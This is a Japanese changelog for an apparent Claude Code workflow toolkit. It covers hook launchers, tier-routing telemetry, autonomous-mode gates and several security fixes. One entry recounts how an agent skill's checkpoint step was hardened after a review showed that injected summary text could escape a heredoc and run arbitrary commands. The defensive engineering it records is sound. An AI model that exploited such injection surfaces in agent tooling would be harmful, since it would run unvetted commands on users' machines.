- **NUL 境界原則の機械検査を追加**: `tests/test_nul_boundary_lint.py` を新設し、AST で `str.join` の呼び出しを全件検出したうえで、宣言マーカー `# nul-boundary: allow(<理由>)`（`tokenize.COMMENT` 限定・理由 5 文字以上）が付いていない使用を違反として検出する。外部由来文字列による境界偽装（改行結合した行集合を機械パースする箇所で発生しうる）を、レビューの目視ではなくテストで恒久的に塞ぐ
- **`.claude/docs/nul-boundary.md` を新設（配布対象）**: 「機械可読な行集合の区切りは NUL・改行は人間可読出力のみ」という NUL 境界原則と、`allow` 宣言の書式・判断基準をまとめた規約文書

### 変更

- **配布 hook 8 本・`src/c3` 4 本の `join` 使用箇所に `allow` 宣言コメントを追記**（追跡対象 29 件）。`consolidate_memory.py` / `permission_handler.py` / `planner_check.py` / `recall_inject.py` / `restore_session.py` / `statusline.py` / `stop.py` / `dev-workflow/scripts/review_hint_inject.py`、`adapters.py` / `cli_tier.py` / `cli_update.py` / `db.py` が対象。**いずれもコメント追記のみでロジック変更はなく、原則に照らした是正が必要な箇所は 0 件だった**（既存の join は全て人間可読出力向けと確認）
- **dev-workflow の「運転モードによるゲート挙動の切替」ブロックの記述を更新**: 自律モード時にも常に人間が判断する関所を「非可逆操作・情報不足の質問・重量フェーズ着手前の usage 確認」の 3 類型から、**「非可逆操作・情報不足の質問」の 2 類型**へ縮退した。あわせて、`autonomous-mode` skill は配布元限定で配布物に含まれないこと・**利用先では自律宣言が常に無効（＝ HITL で動作）** であることを本文に明記した（配布元での自律モード規約改訂に伴う、配布物側の記述整合）

### 後方互換

- **破壊的変更なし**。`autonomous-mode` skill は wheel 非収録で利用先には存在せず、自律モードそのものを起動できない。今回の dev-workflow の変更は「有効な自律宣言があるときの説明文」に閉じており、既定の HITL 動作（各ゲートを AskUserQuestion で実行）は無変更のため、利用先の実挙動は変わらない
- NUL 境界 lint は配布物に対する追加検査であり、既存 hook / CLI の動作は不変（コメント追記のみ）

## [2.51.1] - 2026-07-22

### 修正

- **setup skill が Skill ツール（AI）から起動できず、init-session の自動チェーン（G-2）が機能しない defect を修正**: `setup/SKILL.md` の frontmatter `disable-model-invocation: true`（2026-05-03 の commands→skills 移行時に付与）が、v2.38.0 で導入した /start→/init-session→/setup 自動チェーン設計と矛盾していた。利用先の初回導入（`SETUP_NEEDED` 検出時）でチェーン起動がブロックされ、手動での `/setup` 実行を強いられていた（利用先プロジェクトで実地確認）。frontmatter からフラグを削除し、代わりに本文へ起動経路の制約（ユーザーの `/setup` 明示呼び出し・init-session G-2 チェーンの 2 経路のみ。それ以外の自発起動は禁止）を明記した

### 後方互換

- 既存利用先への影響なし。setup 実施済みプロジェクト（`setup_done.flag` あり）では G-2 が発火しないため挙動不変。破壊的変更なし

## [2.51.0] - 2026-07-18

### 追加

- **`c3 run` サブコマンド新設（python 呼び出し口）**: `c3 run <script> [args...]` / `c3 run -c <code>` / `c3 run -m <module>` の 3 形式で、c3 をインストールした Python インタープリタ（`sys.executable` と同一プロセス・runpy ベース）でスクリプトを実行する。素の macOS 12.3+ や `python` エイリアスの無い Linux で無印 `python` 起動子が解決できず**全 hook が沈黙する**問題（v2.50.0 の MCP バグと同型）の構造解。`--` を含む全トークンを無加工で `sys.argv` へ転送（`cli.main` の専用ディスパッチ）・`-c`/`-m` は CPython と同じ cwd インポート挙動・実行後に `sys.argv`/`sys.path` を復元
- **`c3 doctor` の hook 起動子検証**: 配布 `settings.json` の hooks / statusLine の起動子トークンを検証し、無印 `python` 形式は WARN（`c3 update` での移行案内）・`c3` が PATH 解決不能または `--version` プローブ失敗は **FAIL**（全 hook 沈黙の帰結と、壊れた c3 に依存しない `pip install --force-reinstall claude-code-conductor` 等の復旧手段を案内）
- **無印 python 起動子の lint テスト**: 配布物（settings.json・skills・agents・hooks docstring）に素の `python` 起動形が混入したら赤になる検査を追加。行頭・パイプ後に加え `&&`・`;`・バッククォート・`$(`・単独 `&` 直後の複合コマンド形も検出

### 変更

- **配布 `settings.json` の hook 起動子 29 箇所を `c3 run` 語彙へ全面置換**（hooks 18 本＋statusLine）。`${CLAUDE_PROJECT_DIR}` 変数展開の経路は不変
- **parallel-agents SKILL.md の checkpoint 記録手順を注入耐性の高い方式へ刷新**: 自由記述サマリの `c3 run -c` 文字列直接埋め込み（二重コンテキスト注入面）→ heredoc 方式（E レビューで終端行衝突の任意コマンド実行を実機実証）→ **親 Claude が Write ツールで固定パス `.claude/tmp/wave-checkpoint-summary.txt` へ直書きし、bash は固定コード＋固定パス引数のみを実行する方式**（bash に可変内容を一切渡さない構造でクォート脱出クラスまで排除）へ段階的に是正。禁止事項（heredoc 復元・固定コード改変・本文貼り付け）を NG 例付きで明記
- `.claude/docs/config-policy.md` 落とし穴6 の誤記載 2 件を是正（`worktree_guard.py` は Write/Edit 専用で Bash 経由の本落とし穴には無関係・実装に存在しない「`c3 update --dry-run` の warning」案内を削除）
- `record_agent_outcome.py` ほか配布 skill/docs 内の実行例を `c3 run` 語彙へ更新

### 修正

- `c3 doctor` の `_check_settings_json()` / `_check_hook_launchers()` の例外処理を分岐: `json.JSONDecodeError`（ユーザー起因の設定ミス）は **ERR（exit 1）**・`OSError`/`RecursionError`/`MemoryError`/`UnicodeDecodeError`（環境・リソース要因）は WARN。不正 UTF-8 の settings.json で未捕捉クラッシュしていた問題も解消

### 破壊的変更

- **配布 `settings.json` の hook / statusLine 起動子が `python` から `c3 run` 前提に変わる**。利用先は `c3 update` で settings.json が新形式に更新される（`c3` は pip インストール済みなら PATH 解決可能）。**settings.json を直接カスタムしている場合**は `c3 update --dry-run` で差分を確認し、カスタムは `settings.local.json` へ移してから update すること。旧（python 語彙）のままでも従来どおり動作する環境では即時の実害はないが、doctor が WARN で移行を案内する

### 後方互換

- `c3 run` 追加による既存サブコマンドへの影響なし（`run` のみ `cli.main` 直接ディスパッチの明示的例外・docstring 記載）。`c3 update` の枠組み・レポート/state の場所は不変

## [2.50.0] - 2026-07-17

### 修正

- **MCP 設定の `command` を `sys.executable` 絶対パス化（Codex / Cursor adapter）**: 生成される `.codex/config.toml` / `.cursor/mcp.json` の `command` が `"python"` ハードコードだったため、無印 `python` が存在しない環境（macOS 12.3 以降の標準 / Homebrew）・pipx / venv 隔離（`No module named c3`）・GUI 起動の Codex（シェル PATH 非継承）で MCP サーバーが起動時エラーになり `c3_ask_user_question` が使えなかった問題を修正。`c3 init` / `c3 update --platform` を実行した Python の絶対パスを埋め込む（TOML は既存 `_toml_escape` でエスケープ）。X 上の実利用報告「Claude Code だと動くが Codex だと起動時にエラーで読み込まれない」が起点

### 追加

- **`c3 doctor` の MCP 起動自己診断**: 生成済み config（`.codex/config.toml` / `.cursor/mcp.json`）から `command` を読み取り、(a) 実行可能性 (b) `<command> -c "import c3"` の成否を検証する。失敗時は WARN と `c3 update --platform <p>` での再生成を案内。この種の環境起因の起動失敗を利用者が一発で自己診断できるようにした

### 変更

- `.claude/docs/platform-adapters.md` の「既知の制限」に、Codex の trust 要件（未 trust プロジェクトの `.codex/config.toml` は**エラーなしで無視**される・trust 手順）・`command` 絶対パス化の理由・adapter 生成物のマシン固有性（チームで共有せず各マシンで `c3 init/update --platform` 再生成する運用）を追記

### 後方互換

- 既存の生成済み config は次回 `c3 update --platform` 実行まで従来のまま。再生成すると `command` が実行環境の絶対パスに変わる（マシン固有・意図された挙動。チーム共有リポジトリでは各メンバーが自マシンで再生成する）。**破壊的変更なし**

## [2.49.0] - 2026-07-17

### 追加

- **運転モード切替の接続点（autonomous-mode 対応・既定 HITL・非破壊）**: dev-workflow に「運転モードによるゲート挙動の切替」集中参照ブロックを 1 つ追加（既存 10 承認ゲート本文は無改変）。session.tmp の `モード:` 行が有効な自律宣言のときのみ `.claude/skills/autonomous-mode/SKILL.md` のゲート対応表へ委譲する。**自律モード skill 本体は配布対象外**（配布元でのドッグフーディング熟成中・利用先には存在しないためモード行検証が常に無効＝完全従来動作で挙動変化ゼロ）
- **init-session のモード行復元導線**: Step 1/3/5 に `モード:` 行の読込・サマリ表示（`運転モード:`）・自律復帰分岐を追加。plan-path は表示用 SR L-2 とは別の**パス用封じ込め型防御**（改行/NUL 除去→realpath 正規化→許可ルート `~/.claude/plans/` のみへの封じ込め→実在確認）を機械実行（`mode_line.py` へのパイプ渡し・目視代替禁止・スクリプト不在時は無効=HITL の fail-closed）で検証する。無効時は「HITL で継続」を明示表示
- **配布除外の 3 ファイル同期＋機械検査**: `_excludes.py` / `hatch_build.py` に `skills/autonomous-mode/*`、`.gitignore` に `.claude/skills/autonomous-mode/` を追加（配布切替は 3 行削除で往復可）。`tests/test_excludes.py` に 3 ファイル同期の同一性検査（importlib＋正規表現フォールバック）・除外パターン検査・モード行有効性判定テスト（空白パス・symlink/junction 偽装・CLI 契約）計 12 件を追加

### 変更

- `agents/architect.md`・`agents/planner.md` の tools に `Edit` を追加、`skills/report-timestamp/SKILL.md` に「Bash 非保持エージェントは親がタイムスタンプを取得しファイル名確定済みで渡す（手採番禁止・Bash 追加は最小権限維持のため採らない）」節を追記（2026-07-14 の設計監査で確定した運用契約の明文化）

### 後方互換

- `モード:` 行が無い session.tmp では全ゲートが従来どおり AskUserQuestion で動作（機械検証で担保）。wheel の `_template/` 一覧は本リリース前後で増減なし（HEAD 基準ビルドとの全数比較で確認）。**破壊的変更なし**

## [2.48.1] - 2026-07-15

### 修正

- **Claude Code v2.1.210 以降の起動時警告を解消**: `settings.json` の permission allow ルールから no-op だった `Glob(**)` / `Write(...)` 系 11 件を削除した。Claude Code の permission チェックでファイル系ルールとして有効なのは `Read(path)`（Read / Grep / Glob 等の読み取り系をカバー）と `Edit(path)`（Edit / Write / NotebookEdit 等の編集系をカバー）のみで、削除したルールは元から効いていなかったが、Claude Code v2.1.210 で起動時に deprecation 警告が表示されるようになったため整理した。あわせて対応漏れだった `Edit(.claude/tmp/**)` を追加（旧 `Write(.claude/tmp/**)` の意図を有効な形で引き継ぎ）

### 後方互換

- 許可の実挙動は不変（削除したのは permission チェックに参照されないルールのみ）。**破壊的変更なし**

## [2.48.0] - 2026-07-07

### 追加

- **並列経路の record `--tier` 明示を不要化（T8・ADR-AS-4 解消）**: applied-state（`.claude/state/tier_autoapply.jsonl`）に `task_id` フィールドを追加し、`record_agent_outcome.py` が `(session_id, role, task_id)` の全一致で実適用 tier を一意解決できるようにした（優先2a）。並列 wave 内の複数 wt_developer が同一 session_id でも task 単位で分離される。task 一致行が 0 件なら従来の「session 最新行」（優先2b）へフォールバックし後方互換（task 未指定の逐次経路は挙動 bit 一致）。`--tier` 明示は優先1 の escape hatch として存続
- **`C3_TASK_ID:` マーカー**: parallel-agents skill の起動プロンプトに機械可読マーカー行（`C3_TASK_ID: {task_id}`）を必須注入し、`tier_autoapply.py` が行頭アンカー＋厳格書式（`[A-Za-z0-9._-]{1,200}`・first-match）で抽出して jsonl に記録する。allowlist が制御文字・秘密情報パターンを構造的に排除（誤抽出・秘密混入・ReDoS 耐性を security-review で確認済み）。マーカー不在（逐次経路等）は `task_id: null` で従来挙動
- **2b フォールバック警告（additive）**: record が `--task` 指定かつ task 一致 0 件かつ当該 session/role に task_id 非 null 行が存在する場合のみ、stderr に 1 行警告（マーカー運用中の真の突合失敗に限定・純逐次 0 回・並列正常 0 回の発火設計・警告のみで戻り値/exit code 不変・task 値は `_mask_secrets`＋repr の二段防御で表示）

### 変更

- parallel-agents SKILL.md: 2-E / 2-F-4 の wt_developer 向け `--tier` 付与ルールと bash 例を撤去し「applied-state task 突合で機械解決・`--task` は突合の必須キー」に一本化。2-C にマーカー注入手順（三者一致責務: 親 Claude が同一 task_id 変数から description / マーカー / `--task` へ転記）と不均質 wave でのマーカー必須性を明記。wt_tester の「`--tier` を付けない」は不変
- 旧 ADR-AS-4 注記（「worktree state 分離で session_id 一致でも読めないことがある」）は E2E 実測（並列 wt_developer×2）で反証し解消形に更新: hook の書き込み先は cwd リーク下でも `__file__` 基準で常に main の `.claude/state/`（worktree 側 jsonl 0 件を実測確認）

### 後方互換

- 全て additive（jsonl はキー追加のみ・既存 7 フィールド不変・読者 `tier_gap_check.py` は無改修で耐性確認済み・record は task 未指定経路が bit 一致・DB migration なし）。既存 fail-safe（kill-switch `C3_TIER_AUTOAPPLY_DISABLE`・全例外 exit 0・壊れ行 skip・5MB 上限・symlink 防御）は不変。**破壊的変更なし**

## [2.47.0] - 2026-07-07

### 追加

- **tier-routing 機械適用（フェーズ3）**: 新規 PreToolUse hook `tier_autoapply.py`（matcher: Agent の2本目）が、`model:` 無指定の developer / wt_developer 起動に推奨 Tier を `hookSpecificOutput.updatedInput` で**自動注入**する。従来のソフト適用（additionalContext で親に `model:` 明示を指示する honor system）が持っていた「サイレント非遵守」リスクを構造的に解消。**明示指定は尊重**（無指定時のみ注入・fork は対象外）。注入の有無に関わらず hook が実適用値を `.claude/state/tier_autoapply.jsonl` に機械記録し（**適用者=記録 SSOT**）、`record_agent_outcome.py` の tier 解決はこの applied-state を優先2として読む（LLM の tier 申告を排除。tier_selection.json は優先3に降格・併存）。kill-switch: 環境変数 `C3_TIER_AUTOAPPLY_DISABLE=1`。fail-safe: 全例外で素通り・ワークフローを止めない。実装は T0 実機検証（tool_input への model 出現・updatedInput の実効・permissionDecision 省略形の成立）を経て確定
- **学習記録の欠落検知（P3）**: 新規 `tier_gap_check.py` が Stop（session_stop の Phase 4）で「Agent 起動 N 件 vs outcome 記録 M 件」を突合し、欠落の可能性を stderr 1行で警告する（**警告のみ・副作用なし**）。突合は developer のみ（tester は起動と記録のカーディナリティが契約上不一致のため対象外）・session_id が取れた行のみ・`K' = N − M − Z_role`（session 内 NULL 記録の減算・恒久抑止しない）・直近5分の起動は中間状態として除外。honor system＋機械検知の二段構え

### 修正

- **`select_tier.py` の prompt_prefix マスク順序を是正（pre-existing）**: 切り詰め→マスクの順だったため、200字境界をまたぐ PEM ブロック等の閉じタグ必須パターンで秘密情報が `tier_selection.json` にすり抜けて保存され得た。マスク→切り詰めの順に修正（レビューの横展開点検で発見・実証済み）

### 変更

- dev-workflow / parallel-agents SKILL.md から developer 起動時の手動 `model:` 指定手順と ADR-AS-2 のエスケープハッチ（指定≠推奨なら `--tier` 付与）を撤去（hook が自動適用・記録するため不要化）。`[tier-routing 推奨]` の表示文言も「hook が自動適用・変えたい時のみ明示」に更新（推奨 Tier の表示自体は維持）
- 並列経路（parallel-agents）の record `--tier` 明示ルール（ADR-AS-4）は当面維持（applied-state とのタスク突合精度を実データで確認後、後続リリースで一本化予定）

### 後方互換

- 全て additive（新規 hook 2本＋settings.json への登録追加・既存 `check_agent_invocation.py` は不変）。kill-switch で従来のソフト適用相当（frontmatter/明示指定）へ即時復帰可能。`tier_selection.json` の役割・スキーマは不変。applied-state（`tier_autoapply.jsonl`）は gitignore/配布除外済みの state ディレクトリ配下で wheel に混入しない。**破壊的変更なし**

## [2.46.0] - 2026-07-07

### 追加

- **`c3 metrics` コマンドを新設（効果の総括メトリクス）**: 「C3 を使うと何がどれだけ良かったか」を横断で確認する CLI。①事前検出実績（レビューが出荷前に捕捉した指摘の深刻度付きヘッドライン `fixed かつ Medium 以上 N 件`・reviewer×severity×decision マトリクス・直近実例。severity 未記録は `unknown` として併記されヘッドラインが下限値であることを明示）②差し戻しの月次傾向（暦月ゼロ埋め・1セッションあたり件数）・fix-cycle 近似分布・帰属 role 分布（review/development/other 別掲）③手戻りコスト概況（session 粒度近似・注記付き・`overall_ratio ≤ 1.0` 保証）。`--json` / `--since` / `--months`（上限 120）/ `--examples` 対応。集計は `agent_outcomes` / `agent_cost_runs` / `review_decisions` の read-only 消費で、**tier-routing の bandit 学習シグナル（`BANDIT_GATES`・E-1/E-2 除外）には一切干渉しない**。DB 由来文字列は `_sanitize_tree` で人間向け・`--json` 両経路とも一律サニタイズ。
- **migration 006: `review_decisions` に `severity` 列を追加**（nullable TEXT・additive。既存行は NULL のまま保持され `c3 update` 後のセッション開始時に自動適用）。
- **`record_review_decision.py` の拡張**: `--severity`（critical/high/medium/low・大小文字非依存・語彙外は警告＋NULL で記録続行の フェイルセーフ）、`--reviewer design-critic`、`DC-XX-NNN` 形式の checklist-id を受理。`insert_review_decision` にはレガシースキーマ（severity 列不在）への旧 7 列 INSERT フォールバックと二層目の軽量検証（接頭辞・語彙・長さ・型ガード）を追加。
- **`sanitize_terminal_text` が U+2028/U+2029（Unicode 行区切り）も除去対象に**（init-session の SR L-2 サニタイズ仕様と整合）。

### 変更

- **dev-workflow の判断記録カバレッジを拡大（運用変更・forward-only）**: E-1/E-2 の「全て対応する」パス（従来は記録なし＝fixed 実績の最大の欠測経路）と C-3（design-critic 指摘）に severity 付きの `record_review_decision.py` 記録ステップを新設。`[CR-NEW]`/`[SR-NEW]` も記録対象になった（従来は運用指示で記録対象外）。`--finding` には指摘本文を逐語引用せずシェルメタ文字を含まない短い要約を書く（`--note` と同じ規律）。
- severity の供給経路: `critical` は security-reviewer のみが供給し得る（code-reviewer / design-critic は high/medium/low の3段階）。ヘッドラインの critical 内訳が 0 のままでも異常ではない。

### 後方互換

- DDL は additive のみ・新引数は全て optional・`--severity` 省略の従来コマンドは無警告 exit 0 で完全後方互換・review-hint 注入（`review_hint_inject.py`）は不変。**破壊的変更なし**（記録カバレッジの拡大は運用変更であり、既存インターフェース・保存済みデータ・ヒント注入はすべて従来どおり動作する）。

## [2.45.0] - 2026-07-05

### 追加

- **stop.py に patterns.json 肥大検知ガードを新設**: `DESCRIPTION_WARN_LENGTH = 1000` を超える description を持つ既存エントリを、毎 Stop 時に stderr で警告する（削除・切り詰めはしない警告のみ・promoted 含む全件監査）。取り込みガード `MAX_DESCRIPTION_LENGTH=500` は session.tmp 経由の正規記録経路にしか効かず、LLM が patterns.json を直接 Edit する経路の肥大を検知できなかった穴を埋める別レイヤの機械防御（配布元で実際に 1 件 2,000〜3,000 字 × 19 件 = 98KB まで肥大し init-session の Read が上限超過した事故が契機）。fail-safe 二段（防御的実装 + 呼び出し側 try/except）で Stop 処理自体は止めない。

### 修正

- **patterns.json に非 dict エントリが混入すると毎 Stop で永続クラッシュする問題を修正**: `update_patterns` の expiry/trust ループと新規観測 ingestion マージループがともに dict 前提で、直接 Edit・マージ事故等で文字列や null が混入すると `AttributeError`/`TypeError` で異常終了していた。クラッシュ地点が `save_patterns` より前のため不正エントリは修復されず、**以降の全 Stop 実行が毎回失敗して学習記録（新規観測・trust 再計算）が更新されない自己修復不能な障害状態**になっていた。両ループに isinstance ガードを追加し、非 dict エントリは保持スキップ（`registered_date` parse 不能時の既存慣行と対称）で完走する。
- **肥大警告出力の id を無害化**: 直接 Edit 経路由来の id は長さ・型検証を通らないため、`_INHERIT_SANITIZE_RE`（制御文字・U+2028/U+2029 除去）+ `MAX_ID_LENGTH` 切り詰めを適用してから stderr へ出力する（ANSI エスケープ等によるターミナル出力改ざんの防止）。

### 後方互換

- `.claude/hooks/stop.py` とそのテストのみの変更で `src/c3/` に変更なし。**破壊的変更なし**。警告は stderr 1 行のみで patterns.json の内容・スキーマ・既存の expiry/trust/promotion_candidate 計算は不変。

## [2.44.0] - 2026-07-04

### 修正

- **PreCompact checkpoint の多重発火をデバウンスで冪等化**: Claude Code ハーネスは 1 回の `/compact` で PreCompact hook を複数回起動することがあり（実測 2〜4 回・payload 違い・公式 docs 非記載の undocumented 挙動）、セッションファイルに同一 checkpoint ブロックが堆積していた（実測で 1 日分ファイルの約 8 割がノイズ化し、翌セッション復元時の読み込みコンテキストを浪費）。`pre_compact.py` が追記前に当日セッションファイル末尾の PreCompact checkpoint timestamp を読み、10 秒以内の再起動なら追記をスキップする。timestamp 不在・parse 不能時は fail-open（従来どおり追記）。実装には ReDoS 対策（行長 512 上限・正規表現を使わない手続きパース）・未来日時 checkpoint の棄却（スキュー許容 60 秒・デバウンス恒久停止の防止）・行区切り文字サニタイズ・stderr 診断ログの切り詰め（64 字）を含む。実機 E2E で 1 compact = 1 ブロックを確認済み。
- **PreCompact hook の仕様外 additionalContext stdout 出力を撤去**: PreCompact は公式仕様上 `hookSpecificOutput.additionalContext` をサポートしない（サポートされるのは top-level `decision: "block"` + `reason` のみ）。C3 は従来この仕様外 JSON を stdout に出力しており、現行ハーネスの `/compact` で「PreCompact hook JSON output validation failed」警告を誘発していた（additionalContext の注入自体もモデルに届いていた保証がない）。`pre_compact.py` を checkpoint 追記専念に変更し、JSON stdout 出力と `SAVE_INSTRUCTION` 定数を削除。セッションファイルの更新は運用ルール（現在地の常時更新・タスク完了ごとの更新）で担保されているため機能上の後退はない。実機で警告の消滅を確認済み。

### 後方互換

- `.claude/hooks/pre_compact.py` とそのテストのみの変更で `src/c3/` に変更なし。**破壊的変更なし**。`session_utils.append_checkpoint()` の契約（parallel-agents の wave checkpoint と共用）・`settings.json` の hook 登録は不変。

## [2.43.0] - 2026-07-03

### 変更

- **tier-routing 学習シグナルの客観化と bandit のイベントログ導出化（フェーズ2.5）**: v2.42.0 ソフト適用の実運用で確定した 2 つの構造問題（escalation×ソフト適用による sonnet 探索閉塞デッドロック・レビュー指摘由来の失敗シグナルがモデル能力とタスク難度と レビュワー厳しさの混合物になる問題）を解消する。
  - **失敗シグナルの客観化**: bandit（推奨算出）と escalation の failure rate に集計されるのは `BANDIT_GATES`（D-2.5 / D-3 / D-5 / D-2.5-stuck）の客観ゲートのみになった。E-1/E-2 レビュー指摘由来の記録は**イベントログとして保存を継続**しつつ、集計からは成功・失敗とも対称に除外する（developer の仕事は「動く実装」であり「レビュワーに指摘されない実装」ではない、というシグナル哲学）。
  - **bandit のイベントログ導出化**: `read_agent_tier_params` は `agent_outcomes` イベントログからの導出集計（gate フィルタ付き GROUP BY・placeholder は `len(BANDIT_GATES)` から動的生成）になった。シグナル定義の変更が**過去ログへ遡及適用**されるため、今後の調整で学習データのリセットが不要になる。戻り値契約は不変で select_tier.py / `c3 tier stats` は無改修。
  - **失敗率の時間ベース窓**: `read_agent_failure_rate` の窓が「直近 N 件」から「時間ベース」（`C3_FAILURE_WINDOW_DAYS`・既定 14 日）になった。古い失敗が失効 → サンプル 5 件未満で escalation 停止 → 敗者復活が自然に働き、sonnet 閉塞が解消される（実機で `(None, 1)`・escalation 非発動を確認済み）。
  - **stuck failure の新設**: dev-workflow D-2.5 が `debug-needed-*.md` 検出時（削除前）に `--gate D-2.5-stuck` で developer failure を記録する。「その tier が自力で完走できなかった」という最も客観的な能力シグナル。
  - `record_agent_outcome.py` はイベント記録のみに簡素化（bandit 更新呼び出しを削除）。

### 破壊的変更

- **旧学習テーブル `agent_tier_bandit` を DROP**（migration 005 が `c3 update` 後の session 開始時に自動適用）。累積 α/β は `agent_outcomes` からの導出に置き換わるため**学習データ自体は失われない**（イベントログから新ルールで即再計算される）。
- **`src/c3/db.py` の `update_agent_tier_params` を削除**（bandit は書き込み更新されず読み取り時導出になったため）。
- **v2.41.0 で deprecated 化したシム 5 関数を削除**: `read_tier_params` / `read_tier_failure_rate` / `update_tier_params` / `record_tier_recent_outcome` / `sync_tier_bandit_cost`（予告どおりの削除。直接呼んでいるカスタマイズは移行が必要）。
- **`read_agent_failure_rate` のシグネチャ変更**: `last_n` 引数を撤去し `window_days`（時間窓）に置換。

### 後方互換

- `read_agent_tier_params` の戻り値契約（`{tier: (alpha, beta, trials)}`・初期値・DB 不在フォールバック）は不変。環境変数（`C3_TIER_EPSILON` / `C3_TIER_COST_LAMBDA` / `C3_ESCALATION_THRESHOLD`）・`LEARNING_THRESHOLD=30`・cost-aware tie-break・ソフト適用（v2.42.0）のロジックは不変。新 env `C3_FAILURE_WINDOW_DAYS` は任意設定（未設定時 14 日）。
- 集計対象 gate の限定により `c3 tier stats` の trials 表示は従来より少なくなる（正しいデータでの数え直しであり意図した挙動）。レビュワー系 role（E gate の記録しか持たない role）は bandit 上恒久 uniform 表示になる。

## [2.42.0] - 2026-07-03

### 追加

- **tier-routing ソフト適用（フェーズ2）**: 推奨 Tier を「表示のみ」から「適用指示」に前進させた。`select_tier.py` の additionalContext が「developer / wt_developer を Agent ツールで起動する際は `model:` を明示指定して推奨 Tier を適用すること」という親 Claude への行動指示を出す（uniform 期＝学習データ収集中も適用・fork は model 上書き不可のため対象外・tester 等の他 role と親 Claude ペルソナ role は対象外）。
  - **学習記録の帰属整合（ADR-AS-1）**: `record_agent_outcome.py` の developer subagent 記録（`--tier` 省略時）は、frontmatter 自己解決より先に `tier_selection.json` の `tier`（→`suggested_model`）を SSOT として機械解決する。tier 値の LLM 申告をゼロに保ったまま、ソフト適用で haiku/opus を実行した探索データを正しいセルに帰属できる（frontmatter は sonnet 固定のため従来方式では表現不能だった）。非文字列ガード・`resolve_tier` 正規化・TIERS ホワイトリストの三段検証付きで、不成立時は frontmatter fallback。
  - **並列（worktree）経路は `--tier` 明示（ADR-AS-4）**: `.claude/state/` は gitignored で worktree に複製されないため、parallel-agents の wt_developer→developer 記録は親 Claude が起動時に適用した推奨 Tier と同値を `--tier` で明示する（record スクリプトのコード変更なしで state 分離問題を経路設計で回避）。
  - **エスケープハッチの機械条件化（ADR-AS-2）**: 「起動時に指定した `model:` が推奨 Tier と異なる場合は必ず同値を `--tier` に付す」という観測可能な二値条件に統一（旧「意図的に」という主観語を廃止）。
  - **実機検証済み**: worktree isolation 下でも Agent 呼び出しの `model:` 上書きが有効であること（frontmatter sonnet の wt_developer が haiku で稼働）、記録 tier と実使用 tier の一致（`c3 tier stats`）を実測確認。

### 変更

- **レビュー指摘時の帰属語彙に tester を追加**: dev-workflow の E-1/E-2 帰属判定を `{developer|architect|planner}` から `{developer|tester|architect|planner}` に拡張し（テストコード欠陥起因の指摘は tester failure）、D-3 不合格時の記録も D-5 と同じ欠陥所在判定（tester|developer）に統一。従来はテスト起因の指摘でも developer に failure が付く誤帰属だった。

### 後方互換

- `tier_selection.json` が存在しない・`tier` フィールドを持たない環境では従来どおり frontmatter 自己解決に fallback する。環境変数（`C3_TIER_EPSILON` / `C3_TIER_COST_LAMBDA` / `C3_ESCALATION_THRESHOLD`）・`LEARNING_THRESHOLD=30`・cost-aware tie-break・DB スキーマ・公開 API/CLI に変更なし。**破壊的変更なし**。
- v2.41.0 で「次リリースで削除予定」とした `src/c3/db.py` の deprecated シム（`read_tier_params` / `read_tier_failure_rate` / `update_tier_params` / `record_tier_recent_outcome` / `sync_tier_bandit_cost`）は本リリースでは削除せず残置する（本リリースは `.claude/` 側のみの変更で src/c3 に触れないため。削除は次の src/c3 改修リリースで実施）。

## [2.41.0] - 2026-07-03

### 変更

- **tier-routing 学習シグナルを role 別・per-gate 記録に再設計**: 従来の学習記録には (a) 記録される tier が「hook が推奨した tier」であり「エージェントが実際に使った tier」ではない**帰属ズレ**、(b) 記録がフェーズ E-2 の 1 箇所のみ（1 ワークフロー = 最大 1 記録）でレビュワーの成功と成果物の手戻りを区別できない**単一シグナル**、という構造的欠陥があった。本リリースで学習基盤を全面的に置き換える。
  - **新テーブル**（migration 004）: `agent_tier_bandit`（PK: role × task_complexity × tier の Thompson Sampling パラメータ）と `agent_outcomes`（per-gate イベントログ。gate/note/session_id 付き）。
  - **新記録 CLI `record_agent_outcome.py`**: `--role/--outcome/--gate/--execution/--complexity` 必須。tier は `agents/{role}.md` frontmatter からスクリプトが自己解決し `resolve_tier` で正規化（LLM の申告に依存しない＝帰属ズレの構造的再発防止）。`--execution subagent` のみ bandit を更新し、`persona`（親 Claude ペルソナ採用時）はイベントログのみ（tier レバーが存在しないため。`--tier` 省略時は `unknown`）。dedupe（`--task` 対応・ESCAPE 付き LIKE・5 分窓）、`--note` の秘密情報マスク→切り詰め、`--gate E-2` 記録時の prompt-history 追記（類似度推定の母数維持）、`--final` での `tier_selection.json` 削除を実装。
  - **記録ポイント**: dev-workflow の A-4/B-3/C-2/C-3/D-2.5/D-3/D-5/E-1/E-2 の各承認ゲートと parallel-agents の 2-D/2-E（タスク単位）に記録ブロックを挿入。学習機会が 1 ワークフロー最大 1 回 → 5〜15 回に増加。E 差し戻し時は指摘の最上流起因（実装→developer デフォルト／設計→architect／計画→planner）に帰属。レビュワー（code-reviewer/security-reviewer/design-critic）は recall（見落とし）が測定不能なため学習対象外。
  - **`select_tier.py`**: 「エージェント定義の frontmatter 指定が優先される」という**誤り文言を修正**（実際は Agent 呼び出し時に `model:` を明示指定すれば上書き可能・fork を除く）。推奨の Thompson データ源を developer × complexity セルに切替（表示に「developer 基準」明記）。ワークフロー開始時の複雑度はセッションファイルの `tier-routing複雑度:` 行に永続化（コンパクション耐性）。
  - **`c3 tier stats`**: role 別グループ表示・`--role` フィルタ追加・cost 表示を `read_tier_cost_rate_summary` 直読みに簡素化。

### 破壊的変更

- **旧学習テーブル `tier_bandit` / `tier_recent_outcomes` を DROP**（migration 004 が `c3 update` 後の session 開始時に自動適用）。既存の学習データ（試行履歴）は**リセットされる**。旧データは帰属ズレにより tier の優劣を測れていないノイズであるため移行しない。
- **`record_tier_outcome.py` を削除**し `record_agent_outcome.py` に置換（`deletions.txt` 記載・`settings.json` の permissions.allow も差替）。旧スクリプトを直接呼んでいるカスタマイズは移行が必要。
- **`c3 tier stats --json` の出力形状を変更**（`learning_progress`/フラット `tier_bandit`/`tier_cost` キーを廃止し role 別構造 `tier_bandit_by_role` 等に変更。互換キーなし）。
- **`src/c3/db.py` の旧 API を整理**: `read_tier_bandit_cost` / `read_recent_outcomes` / `read_tier_cost_for_complexity` / `read_tier_cost_summary` を削除。`read_tier_params` / `read_tier_failure_rate` / `update_tier_params` / `record_tier_recent_outcome` / `sync_tier_bandit_cost` は**混在バージョン安全性のための deprecated シム**（DB 非接続の no-op/初期値返却）として 1 リリースのみ残置し、**次リリースで削除予定**。

### 後方互換

